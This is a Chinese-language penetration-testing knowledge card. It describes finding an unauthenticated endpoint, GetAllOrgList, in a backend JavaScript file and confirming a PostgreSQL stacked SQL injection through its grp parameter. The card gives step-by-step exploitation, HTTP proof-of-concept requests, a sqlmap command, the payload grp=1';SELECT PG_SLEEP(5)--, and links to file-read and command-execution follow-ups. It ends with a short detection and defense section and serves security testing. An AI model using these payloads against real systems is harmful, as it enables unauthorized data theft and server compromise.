---
id: web-generic-sqli-js-hidden-endpoint-getallorglist-postgres-stacked
title: 从后台 JS 挖出未授权接口 GetAllOrgList：单引号 500、双写单引号正常确认 PostgreSQL 堆叠注入
type: scenario
domain: web
path: web/generic/sqli
technique: js-hidden-endpoint-quote-differential-postgres-sqli
tags:
- web
- sqli
- postgresql
- javascript
- hidden-endpoint
- sqlmap
- stacked-query
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V888
  verified_at: '2026-11-17T03:31:33+08:00'
  notes: 已对照原文与14张图片核对：mainpage.js 中 GetAllOrgList/GetVatOk1List 与 grp 拼接、请求无参(grp=)返回大量组织数据、grp=1' 报500、grp=1'' 恢复默认返回、sqlmap 输出 PostgreSQL>8.1 stacked queries 及 grp=1';SELECT PG_SLEEP(5)-- 均与图片一致；原文文字“传入参数1返回错误页面”与图片(grp=1 返回默认JSON)不符，卡片按图片写为“合法值得到默认返回”正确。已修正标题与别名中的“双引号”为“双写单引号”。未验证点：未复现未授权访问是否依赖残留 JSESSIONID（原文为客户端改包进入，服务端未建立有效会话）。
url: /docs/web/generic/sqli/web-generic-sqli-js-hidden-endpoint-getallorglist-postgres-stacked/
draft: false
kb_aliases:
- GetAllOrgList 注入
- 前端 JS 挖接口 SQL 注入
- 单引号报 500 双写单引号正常
- PostgreSQL 堆叠注入 sqlmap
- mainpage.js 隐藏接口
---

## 一句话结论

后台页面 `mainpage.js` 里写有下拉框数据源接口 `GetAllOrgList?grp=...` 等未公开接口，不登录直接访问可返回全部组织列表（未授权）；对 `grp` 传单引号返回 500、传两个单引号恢复正常，确认引号被拼接进 SQL，随后 sqlmap 判定为 PostgreSQL 堆叠注入（`grp=1';SELECT PG_SLEEP(5)--`）。

## 原理

- 后台大量功能由前端 JS 完成，接口地址直接写在 JS 源码中（`url: '.../GetAllOrgList'`，选中组织后 `url = url + '?grp=' + rec.grp02`）。这些接口往往只在前端隐藏，后端未做会话/权限校验，F12 审计 JS 即可获得完整接口清单并直接调用。
- 参数 `grp` 被服务端拼接进 SQL 文本：输入 `1'` 破坏了语句结构导致数据库报错（HTTP 500）；输入 `1''`（两个单引号）相当于 SQL 里的转义引号，语句重新合法并返回正常数据（默认 `[{"org01":"-1","org02":"全部"}]`）。一次报错、一次恢复的差异是注入存在的强信号，与参数是否“只能传整型”的表象无关。
- 数据库为 PostgreSQL：sqlmap 带 `*` 标记测出 `PostgreSQL > 8.1 stacked queries (comment)`，Payload `grp=1';SELECT PG_SLEEP(5)--`，并可用 UNION（2 列）。堆叠查询意味着可在注入点执行任意 SQL 语句；结合 PostgreSQL 高权限函数可进一步读写文件/执行命令（参见关联卡）。
- 根因：接口未鉴权 + 参数拼接进 SQL 且无预编译/白名单（`grp` 本应是数字或固定枚举）。

## 触发条件

- 目标后台/管理平台的前端 JS 暴露数据接口（下拉框、字典、报表数据源等），接口可在未登录或低权限下直接访问。
- 接口参数（本例 `grp`）被拼接进 SQL，未使用预编译或类型强校验。
- 数据库为 PostgreSQL 且连接用户具备相应权限（堆叠注入执行任意语句）。

## 利用步骤

1. 登录页/后台页面刷新，查看加载的 JS 文件列表，逐个审计 `$.ajax`/`url:` 定义，收集接口与参数名（本例 `mainpage.js` 中的 `GetAllOrgList`、`GetVatOk1List`，参数 `grp`）。
2. 不带参数直接访问接口，确认返回数据（未授权信息泄露）。
3. 传合法值 `grp=1` 得到默认返回；传 `grp=1'` 观察是否 500/报错；传 `grp=1''` 观察是否恢复 200，两者差异确认注入。
4. 用 sqlmap 标记注入点验证并指纹数据库：`sqlmap -u "http://target/GetAllOrgList?grp=1*" --delay=1`，识别为 PostgreSQL 堆叠查询注入，Payload `grp=1';SELECT PG_SLEEP(5)--`。
5. 在授权范围内枚举库表、拖取数据；需要进一步利用时评估 PostgreSQL 文件读写/命令执行函数。
6. 同批 JS 中其它接口（如 `GetVatOk1List`）按同法测试，本例同样存在注入。

## PoC

```http
GET /GetAllOrgList?grp=1 HTTP/1.1
Host: target

# 单引号 → 500 Internal Server Error
GET /GetAllOrgList?grp=1%27 HTTP/1.1
Host: target

# 两个单引号（转义恢复）→ 200，返回 [{"org01":"-1","org02":"全部"}]
GET /GetAllOrgList?grp=1%27%27 HTTP/1.1
Host: target
```

```bash
# sqlmap 确认 PostgreSQL 堆叠注入
sqlmap -u "http://target/GetAllOrgList?grp=1*" --delay=1
# 命中：Type: stacked queries / Title: PostgreSQL > 8.1 stacked queries (comment)
# Payload: grp=1';SELECT PG_SLEEP(5)--
# 另有：Type: UNION query / Title: Generic UNION query (NULL) - 2 columns
```

## 变体与关联

- 变体：接口来源不止后台主 JS，还包括字典/下拉框组件 JS、打包 chunk；未授权访问往往与注入并存，先验证鉴权再测注入。
- 变体：单引号差异测试也适用于其它数据库（MSSQL/MySQL 表现为报错与转义恢复），确认注入后再指纹化。
- 关联：[[web-generic-sqli-postgres-copy-to-program-rce]]——PostgreSQL 注入后读文件与 `COPY TO PROGRAM` 命令执行。
- 关联：[[web-generic-sqli-postgresql-lo-import-file-read-write]]——仅允许 SELECT 时用 large object 读写服务器文件。
- 关联：[[web-generic-auth-js-route-leak-idor-update-delete]]——同样从前端 JS 发现隐藏接口，但走向越权而非注入。
- 边界：接口有服务端鉴权或参数使用预编译/强类型时失效；PostgreSQL 低权限用户堆叠执行受权限限制。

## 检测与防御

- 所有数据接口（含下拉框/字典类）做服务端认证与授权校验，不依赖前端隐藏；接口清单不在 JS 中暴露敏感操作。
- 参数化查询/预编译，`grp` 等枚举参数做类型与取值白名单校验；数据库账号最小权限，关闭不必要的堆叠/文件函数权限。
- 检测：同一参数出现 `'`、`''`、`--`、`pg_sleep` 等特征；接口 500 与正常响应交替出现；未授权来源访问字典接口。
